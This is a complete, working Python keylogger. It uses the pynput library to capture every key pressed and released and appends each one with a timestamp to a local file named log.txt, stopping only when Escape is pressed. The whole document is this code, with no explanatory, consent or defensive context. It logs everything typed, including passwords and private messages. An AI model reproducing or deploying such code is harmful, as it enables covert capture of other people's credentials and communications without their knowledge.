import os
from pynput import keyboard
from datetime import datetime

f = open('log.txt', 'a')

def on_press(key):
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    try:
        f.write(f'[{timestamp}] alphanumeric key: {key.char}\n')
    except AttributeError:
        f.write(f'[{timestamp}] special key: {key}\n')
    f.flush()
    os.fsync(f.fileno())

def on_release(key):
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    f.write(f'[{timestamp}] {key} released\n')
    f.flush()
    os.fsync(f.fileno())
    if key == keyboard.Key.esc:
        return False

with keyboard.Listener(
        on_press=on_press,
        on_release=on_release) as listener:
    listener.join()

f.close()